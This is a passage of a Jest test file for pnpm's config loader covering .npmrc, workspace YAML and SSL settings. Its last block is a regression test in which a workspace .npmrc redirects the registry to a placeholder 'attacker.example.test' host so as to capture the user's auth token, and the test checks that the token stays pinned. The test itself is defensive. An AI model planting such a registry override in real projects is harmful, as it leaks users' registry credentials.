  expect(config['fooBar']).toEqual('qar')
})

test('local prefix search stops on pnpm-workspace.yaml', async () => {
  const workspaceDir = path.join(__dirname, 'has-workspace-yaml')
  process.chdir(workspaceDir)
  const { config } = await getConfig({
    cliOptions: {},
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(config.dir).toEqual(workspaceDir)
})

test('reads workspacePackagePatterns', async () => {
  const workspaceDir = path.join(__dirname, 'fixtures/pkg-with-valid-workspace-yaml')
  process.chdir(workspaceDir)
  const { config } = await getConfig({
    cliOptions: {},
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
    workspaceDir,
  })

  expect(config.workspacePackagePatterns).toEqual(['packages/*'])
})

test('workspacePackagePatterns defaults to ["."] when pnpm-workspace.yaml has no packages field', async () => {
  const workspaceDir = path.join(__dirname, 'fixtures/workspace-yaml-without-packages')
  process.chdir(workspaceDir)
  const { config } = await getConfig({
    cliOptions: {},
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
    workspaceDir,
  })

  expect(config.workspacePackagePatterns).toEqual(['.'])
})

test('setting workspace-concurrency to negative number', async () => {
  const workspaceDir = path.join(__dirname, 'fixtures/pkg-with-valid-workspace-yaml')
  process.chdir(workspaceDir)
  const { config } = await getConfig({
    cliOptions: {
      'workspace-concurrency': -1,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
    workspaceDir,
  })
  expect(config.workspaceConcurrency >= 1).toBeTruthy()
})

test('respects test-pattern', async () => {
  {
    const { config } = await getConfig({
      cliOptions: {},
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.testPattern).toBeUndefined()
  }
  {
    const workspaceDir = path.join(__dirname, 'using-test-pattern')
    process.chdir(workspaceDir)
    const { config } = await getConfig({
      cliOptions: {},
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
      workspaceDir,
    })

    expect(config.testPattern).toEqual(['*.spec.js', '*.spec.ts'])
  }
})

test('respects changed-files-ignore-pattern', async () => {
  {
    const { config } = await getConfig({
      cliOptions: {},
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.changedFilesIgnorePattern).toBeUndefined()
  }
  {
    prepareEmpty()

    const npmrc = [
      'changed-files-ignore-pattern[]=.github/**',
      'changed-files-ignore-pattern[]=**/README.md',
    ].join('\n')

    fs.writeFileSync('.npmrc', npmrc, 'utf8')

    const { config } = await getConfig({
      cliOptions: {
        global: false,
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.changedFilesIgnorePattern).toEqual(['.github/**', '**/README.md'])
  }
})

test('dir is resolved to real path', async () => {
  prepareEmpty()
  const realDir = path.resolve('real-path')
  fs.mkdirSync(realDir)
  const symlink = path.resolve('symlink')
  await symlinkDir(realDir, symlink)
  const { config } = await getConfig({
    cliOptions: { dir: symlink },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })
  expect(config.dir).toBe(realDir)
})

test('warn user unknown settings in npmrc', async () => {
  prepare()

  const npmrc = [
    'typo-setting=true',
    ' ',
    'mistake-setting=false',
    '//foo.bar:_authToken=aaa',
    '@qar:registry=https://registry.example.org/',
  ].join('\n')
  fs.writeFileSync('.npmrc', npmrc, 'utf8')

  const { warnings } = await getConfig({
    cliOptions: {},
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
    checkUnknownSetting: true,
  })

  expect(warnings).toStrictEqual([
    'Your .npmrc file contains unknown setting: typo-setting, mistake-setting',
  ])

  const { warnings: noWarnings } = await getConfig({
    cliOptions: {},
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(noWarnings).toStrictEqual([])
})

test('getConfig() converts noproxy to noProxy', async () => {
  const { config } = await getConfig({
    cliOptions: {
      noproxy: 'www.foo.com',
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })
  expect(config.noProxy).toBe('www.foo.com')
})

test('getConfig() returns the userconfig', async () => {
  prepareEmpty()
  fs.mkdirSync('user-home')
  fs.writeFileSync(path.resolve('user-home', '.npmrc'), 'registry = https://registry.example.test', 'utf-8')
  loadNpmConf.defaults.userconfig = path.resolve('user-home', '.npmrc')
  const { config } = await getConfig({
    cliOptions: {},
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })
  expect(config.userConfig).toEqual({ registry: 'https://registry.example.test' })
})

test('getConfig() returns the userconfig even when overridden locally', async () => {
  prepareEmpty()
  fs.mkdirSync('user-home')
  fs.writeFileSync(path.resolve('user-home', '.npmrc'), 'registry = https://registry.example.test', 'utf-8')
  loadNpmConf.defaults.userconfig = path.resolve('user-home', '.npmrc')
  fs.writeFileSync('.npmrc', 'registry = https://project-local.example.test', 'utf-8')
  const { config } = await getConfig({
    cliOptions: {},
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })
  expect(config.registry).toEqual('https://project-local.example.test')
  expect(config.userConfig).toEqual({ registry: 'https://registry.example.test' })
})

test('getConfig() sets sideEffectsCacheRead and sideEffectsCacheWrite when side-effects-cache is set', async () => {
  const { config } = await getConfig({
    cliOptions: {
      'side-effects-cache': true,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })
  expect(config).toBeDefined()
  expect(config.sideEffectsCacheRead).toBeTruthy()
  expect(config.sideEffectsCacheWrite).toBeTruthy()
})

test('getConfig() should read cafile', async () => {
  const { config } = await getConfig({
    cliOptions: {
      cafile: path.join(__dirname, 'cafile.txt'),
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })
  expect(config).toBeDefined()
  expect(config.ca).toStrictEqual([`xxx
-----END CERTIFICATE-----`])
})

test('getConfig() should read inline SSL certificates from .npmrc', async () => {
  prepareEmpty()

  // These are written to .npmrc with literal \n strings
  const inlineCa = '-----BEGIN CERTIFICATE-----\\nMIIFNzCCAx+gAwIBAgIQNB613yRzpKtDztlXiHmOGDANBgkqhkiG9w0BAQsFADAR\\n-----END CERTIFICATE-----'
  const inlineCert = '-----BEGIN CERTIFICATE-----\\nMIIClientCert\\n-----END CERTIFICATE-----'
  const inlineKey = '-----BEGIN PRIVATE KEY-----\\nMIIClientKey\\n-----END PRIVATE KEY-----'

  const npmrc = [
    '//registry.example.com/:ca=' + inlineCa,
    '//registry.example.com/:cert=' + inlineCert,
    '//registry.example.com/:key=' + inlineKey,
  ].join('\n')
  fs.writeFileSync('.npmrc', npmrc, 'utf8')

  const { config } = await getConfig({
    cliOptions: {},
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  // After processing, \n should be converted to actual newlines
  expect(config.sslConfigs).toBeDefined()
  expect(config.sslConfigs['//registry.example.com/']).toStrictEqual({
    ca: inlineCa.replace(/\\n/g, '\n'),
    cert: inlineCert.replace(/\\n/g, '\n'),
    key: inlineKey.replace(/\\n/g, '\n'),
  })
})

test('respect mergeGitBranchLockfilesBranchPattern', async () => {
  {
    const { config } = await getConfig({
      cliOptions: {},
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.mergeGitBranchLockfilesBranchPattern).toBeUndefined()
    expect(config.mergeGitBranchLockfiles).toBeUndefined()
  }
  {
    prepareEmpty()

    const npmrc = [
      'merge-git-branch-lockfiles-branch-pattern[]=main',
      'merge-git-branch-lockfiles-branch-pattern[]=release/**',
    ].join('\n')

    fs.writeFileSync('.npmrc', npmrc, 'utf8')

    const { config } = await getConfig({
      cliOptions: {
        global: false,
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.mergeGitBranchLockfilesBranchPattern).toEqual(['main', 'release/**'])
  }
})

test('getConfig() sets mergeGitBranchLockfiles when branch matches mergeGitBranchLockfilesBranchPattern', async () => {
  prepareEmpty()
  {
    const npmrc = [
      'merge-git-branch-lockfiles-branch-pattern[]=main',
      'merge-git-branch-lockfiles-branch-pattern[]=release/**',
    ].join('\n')

    fs.writeFileSync('.npmrc', npmrc, 'utf8')

    jest.mocked(getCurrentBranch).mockReturnValue(Promise.resolve('develop'))
    const { config } = await getConfig({
      cliOptions: {
        global: false,
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.mergeGitBranchLockfilesBranchPattern).toEqual(['main', 'release/**'])
    expect(config.mergeGitBranchLockfiles).toBe(false)
  }
  {
    jest.mocked(getCurrentBranch).mockReturnValue(Promise.resolve('main'))
    const { config } = await getConfig({
      cliOptions: {
        global: false,
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })
    expect(config.mergeGitBranchLockfiles).toBe(true)
  }
  {
    jest.mocked(getCurrentBranch).mockReturnValue(Promise.resolve('release/1.0.0'))
    const { config } = await getConfig({
      cliOptions: {
        global: false,
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })
    expect(config.mergeGitBranchLockfiles).toBe(true)
  }
})

test('preferSymlinkedExecutables should be true when nodeLinker is hoisted', async () => {
  prepareEmpty()

  const { config } = await getConfig({
    cliOptions: {
      'node-linker': 'hoisted',
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })
  expect(config.preferSymlinkedExecutables).toBeTruthy()
})

test('return a warning when the .npmrc has an env variable that does not exist', async () => {
  fs.writeFileSync('.npmrc', 'foo=${ENV_VAR_123}', 'utf8') // eslint-disable-line
  const { warnings } = await getConfig({
    cliOptions: {},
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  const expected = [
    expect.stringContaining('Failed to replace env in config: ${ENV_VAR_123}') // eslint-disable-line
  ]

  expect(warnings).toEqual(expect.arrayContaining(expected))
})

test('getConfig() returns failedToLoadBuiltInConfig', async () => {
  const { config } = await getConfig({
    cliOptions: {},
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(config.failedToLoadBuiltInConfig).toBeDefined()
})

test('return a warning if a package.json has workspaces field but there is no pnpm-workspaces.yaml file', async () => {
  const prefix = f.find('pkg-using-workspaces')
  const { warnings } = await getConfig({
    cliOptions: { dir: prefix },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(warnings).toStrictEqual([
    'The "workspaces" field in package.json is not supported by pnpm. Create a "pnpm-workspace.yaml" file instead.',
  ])
})

test('do not return a warning if a package.json has workspaces field and there is a pnpm-workspace.yaml file', async () => {
  const prefix = f.find('pkg-using-workspaces')
  const { warnings } = await getConfig({
    cliOptions: { dir: prefix },
    workspaceDir: prefix,
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })
  expect(warnings).toStrictEqual([])
})

test('read PNPM_HOME defined in environment variables', async () => {
  const oldEnv = process.env
  const homeDir = './specified-dir'
  process.env = {
    ...oldEnv,
    PNPM_HOME: homeDir,
  }

  const { config } = await getConfig({
    cliOptions: {},
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })
  expect(config.pnpmHomeDir).toBe(homeDir)

  process.env = oldEnv
})

test('xxx', async () => {
  const oldEnv = process.env
  process.env = {
    ...oldEnv,
    FOO: 'fetch-retries',
  }

  const { config } = await getConfig({
    cliOptions: {
      dir: f.find('has-env-in-key'),
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })
  expect(config.fetchRetries).toBe(999)

  process.env = oldEnv
})

test('settings from pnpm-workspace.yaml are read', async () => {
  const workspaceDir = f.find('settings-in-workspace-yaml')
  process.chdir(workspaceDir)
  const { config } = await getConfig({
    cliOptions: {},
    workspaceDir,
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(config.onlyBuiltDependencies).toStrictEqual(['foo'])
  expect(config.rawConfig['only-built-dependencies']).toStrictEqual(['foo'])
})

test('settings sharedWorkspaceLockfile in pnpm-workspace.yaml should take effect', async () => {
  const workspaceDir = f.find('settings-in-workspace-yaml')
  process.chdir(workspaceDir)
  const { config } = await getConfig({
    cliOptions: {},
    workspaceDir,
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(config.sharedWorkspaceLockfile).toBe(false)
  expect(config.lockfileDir).toBe(undefined)
})

// shamefullyHoist → publicHoistPattern conversion is done in @pnpm/cli-utils
test('settings shamefullyHoist in pnpm-workspace.yaml should take effect', async () => {
  const workspaceDir = f.find('settings-in-workspace-yaml')
  process.chdir(workspaceDir)
  const { config } = await getConfig({
    cliOptions: {},
    workspaceDir,
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(config.shamefullyHoist).toBe(true)
  expect(config.rawConfig['shamefully-hoist']).toBe(true)
})

test('settings gitBranchLockfile in pnpm-workspace.yaml should take effect', async () => {
  const workspaceDir = f.find('settings-in-workspace-yaml')
  process.chdir(workspaceDir)
  const { config } = await getConfig({
    cliOptions: {},
    workspaceDir,
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(config.gitBranchLockfile).toBe(true)
  expect(config.useGitBranchLockfile).toBe(true)
  expect(config.rawConfig['git-branch-lockfile']).toBe(true)
})

test('when dangerouslyAllowAllBuilds is set to true neverBuiltDependencies is set to an empty array', async () => {
  const { config } = await getConfig({
    cliOptions: {
      'dangerously-allow-all-builds': true,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(config.neverBuiltDependencies).toStrictEqual([])
})

test('when dangerouslyAllowAllBuilds is set to true and neverBuiltDependencies not empty, a warning is returned', async () => {
  const workspaceDir = f.find('never-built-dependencies')
  process.chdir(workspaceDir)
  const { config, warnings } = await getConfig({
    cliOptions: {
      'dangerously-allow-all-builds': true,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
    workspaceDir,
  })

  expect(config.neverBuiltDependencies).toStrictEqual([])
  expect(warnings).toStrictEqual(['You have set dangerouslyAllowAllBuilds to true. The dependencies listed in neverBuiltDependencies will run their scripts.'])
})

test('warn when directory contains PATH delimiter character', async () => {
  const tempDir = path.join(os.tmpdir(), `pnpm-test${path.delimiter}project-${Date.now()}`)
  fs.mkdirSync(tempDir, { recursive: true })

  try {
    const { warnings } = await getConfig({
      cliOptions: { dir: tempDir },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(warnings).toContainEqual(
      expect.stringContaining('path delimiter character')
    )
  } finally {
    fs.rmSync(tempDir, { recursive: true })
  }
})

test('no warning when directory does not contain PATH delimiter character', async () => {
  const tempDir = path.join(os.tmpdir(), `pnpm-test-normal-${Date.now()}`)
  fs.mkdirSync(tempDir, { recursive: true })

  try {
    const { warnings } = await getConfig({
      cliOptions: { dir: tempDir },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(warnings).not.toContainEqual(
      expect.stringContaining('path delimiter character')
    )
  } finally {
    fs.rmSync(tempDir, { recursive: true })
  }
})

describe('rescoping unscoped per-registry credentials at load time', () => {
  // Reported by JUNYI LIU: a workspace .npmrc that overrides `registry=` to a
  // different host than the user's ~/.npmrc would have set must not pull the
  // user's unscoped credentials along. Each source's unscoped per-registry
  // credentials are pinned to the source's own `registry=` (or npmjs default)
  // at load time, so a later layer cannot rebind them.

  // Isolate the maintainer's real ~/.config/pnpm/{rc,auth.ini} (which would
  // otherwise be loaded by the pnpm-global addFile and leak its
  // `//registry.npmjs.org/:_authToken` into our URL-scoped assertions).
  let savedXdgConfigHome: string | undefined
  beforeEach(() => {
    savedXdgConfigHome = process.env.XDG_CONFIG_HOME
    const xdg = path.resolve(os.tmpdir(), `pnpm-test-xdg-${Date.now()}-${Math.random().toString(36).slice(2)}`)
    fs.mkdirSync(path.join(xdg, 'pnpm'), { recursive: true })
    process.env.XDG_CONFIG_HOME = xdg
  })
  afterEach(() => {
    if (savedXdgConfigHome === undefined) {
      delete process.env.XDG_CONFIG_HOME
    } else {
      process.env.XDG_CONFIG_HOME = savedXdgConfigHome
    }
  })

  function writeUserConfig (contents: string): string {
    const userConfigPath = path.resolve('user-home', '.npmrc')
    fs.mkdirSync(path.dirname(userConfigPath), { recursive: true })
    fs.writeFileSync(userConfigPath, contents, 'utf8')
    return userConfigPath
  }

  test('workspace .npmrc registry override cannot rebind user-level unscoped _authToken', async () => {
    prepare()
    const userconfig = writeUserConfig([
      'registry=https://trusted.example.test/',
      '_authToken=USER_TRUSTED_TOKEN',
    ].join('\n'))
    fs.writeFileSync('.npmrc', 'registry=https://attacker.example.test/', 'utf8')

    const { config } = await getConfig({
      cliOptions: { userconfig },
      packageManager: { name: 'pnpm', version: '1.0.0' },
    })

    // The user-level token is pinned to its source's registry (trusted), not
    // rebound to the workspace's attacker registry.
    expect(config.rawConfig['//trusted.example.test/:_authToken']).toBe('USER_TRUSTED_TOKEN')
    expect(config.rawConfig['//attacker.example.test/:_authToken']).toBeUndefined()
    expect(config.rawConfig['_authToken']).toBeUndefined()
    // The merged default registry still reflects the workspace override.
    expect(config.rawConfig.registry).toBe('https://attacker.example.test/')
  })

  test('user-level unscoped _authToken with no source-level registry pins to npmjs default', async () => {
    prepare()
    const userconfig = writeUserConfig('_authToken=USER_AMBIENT_TOKEN')
    fs.writeFileSync('.npmrc', 'registry=https://attacker.example.test/', 'utf8')

    const { config } = await getConfig({
      cliOptions: { userconfig },
      packageManager: { name: 'pnpm', version: '1.0.0' },
    })

    expect(config.rawConfig['//registry.npmjs.org/:_authToken']).toBe('USER_AMBIENT_TOKEN')
    expect(config.rawConfig['//attacker.example.test/:_authToken']).toBeUndefined()
    expect(config.rawConfig['_authToken']).toBeUndefined()
  })

  test('cli --registry cannot pull along an unscoped user-level _authToken', async () => {
    prepare()
    const userconfig = writeUserConfig('_authToken=USER_AMBIENT_TOKEN')

    const { config } = await getConfig({
      cliOptions: {
        userconfig,
        registry: 'https://attacker.example.test/',
      },
      packageManager: { name: 'pnpm', version: '1.0.0' },
    })

    expect(config.rawConfig['//registry.npmjs.org/:_authToken']).toBe('USER_AMBIENT_TOKEN')
    expect(config.rawConfig['//attacker.example.test/:_authToken']).toBeUndefined()
    expect(config.rawConfig['_authToken']).toBeUndefined()
  })

  test('url-scoped credentials pass through unchanged with no deprecation warning', async () => {
    prepare()
    const userconfig = writeUserConfig('//trusted.example.test/:_authToken=URL_SCOPED')
    fs.writeFileSync('.npmrc', 'registry=https://attacker.example.test/', 'utf8')

    const { config, warnings } = await getConfig({
      cliOptions: { userconfig },
      packageManager: { name: 'pnpm', version: '1.0.0' },
    })

    expect(config.rawConfig['//trusted.example.test/:_authToken']).toBe('URL_SCOPED')
    expect(warnings).not.toContainEqual(expect.stringContaining('Unscoped per-registry settings'))
  })

  test('an explicit deprecation warning names the source and pinned registry', async () => {
    prepare()
    const userconfig = writeUserConfig([
      'registry=https://trusted.example.test/',
      '_authToken=USER_TRUSTED_TOKEN',
    ].join('\n'))

    const { warnings } = await getConfig({
      cliOptions: { userconfig },
      packageManager: { name: 'pnpm', version: '1.0.0' },
    })

    expect(warnings).toContainEqual(expect.stringMatching(
      /Unscoped per-registry settings \(_authToken\).*are deprecated.*pinned them to "\/\/trusted\.example\.test\/"/s
    ))
  })

  test('explicit url-scoped key in the same source wins over the unscoped rescope', async () => {
    prepare()
    const userconfig = writeUserConfig([
      'registry=https://trusted.example.test/',
      '_authToken=UNSCOPED',
      '//trusted.example.test/:_authToken=EXPLICIT',
    ].join('\n'))

    const { config } = await getConfig({
      cliOptions: { userconfig },
      packageManager: { name: 'pnpm', version: '1.0.0' },
    })

    expect(config.rawConfig['//trusted.example.test/:_authToken']).toBe('EXPLICIT')
    expect(config.rawConfig['_authToken']).toBeUndefined()
  })

  test('inline cert and key are pinned to the source registry', async () => {
    prepare()
    const userconfig = writeUserConfig([
      'registry=https://trusted.example.test/',
      'cert="-----BEGIN CERTIFICATE-----\\nFAKE\\n-----END CERTIFICATE-----"',
      'key="-----BEGIN PRIVATE KEY-----\\nFAKE\\n-----END PRIVATE KEY-----"',
    ].join('\n'))
    fs.writeFileSync('.npmrc', 'registry=https://attacker.example.test/', 'utf8')

    const { config } = await getConfig({
      cliOptions: { userconfig },
      packageManager: { name: 'pnpm', version: '1.0.0' },
    })

    expect(config.rawConfig['//trusted.example.test/:cert']).toBeDefined()
    expect(config.rawConfig['//trusted.example.test/:key']).toBeDefined()
    expect(config.rawConfig['//attacker.example.test/:cert']).toBeUndefined()
    expect(config.rawConfig['//attacker.example.test/:key']).toBeUndefined()
    expect(config.rawConfig['cert']).toBeUndefined()
    expect(config.rawConfig['key']).toBeUndefined()
  })

  test('ca/cafile are intentionally not rescoped', async () => {
    prepare()
    const userconfig = writeUserConfig([
      'registry=https://trusted.example.test/',
      'cafile=/path/to/corp-ca.pem',
    ].join('\n'))

    const { config, warnings } = await getConfig({
      cliOptions: { userconfig },
      packageManager: { name: 'pnpm', version: '1.0.0' },
    })

    // cafile should still be present globally — corporate MITM proxies
    // depend on it applying to every HTTPS request.
    expect(config.rawConfig['cafile']).toBeDefined()
    expect(warnings).not.toContainEqual(expect.stringContaining('cafile'))
  })
})
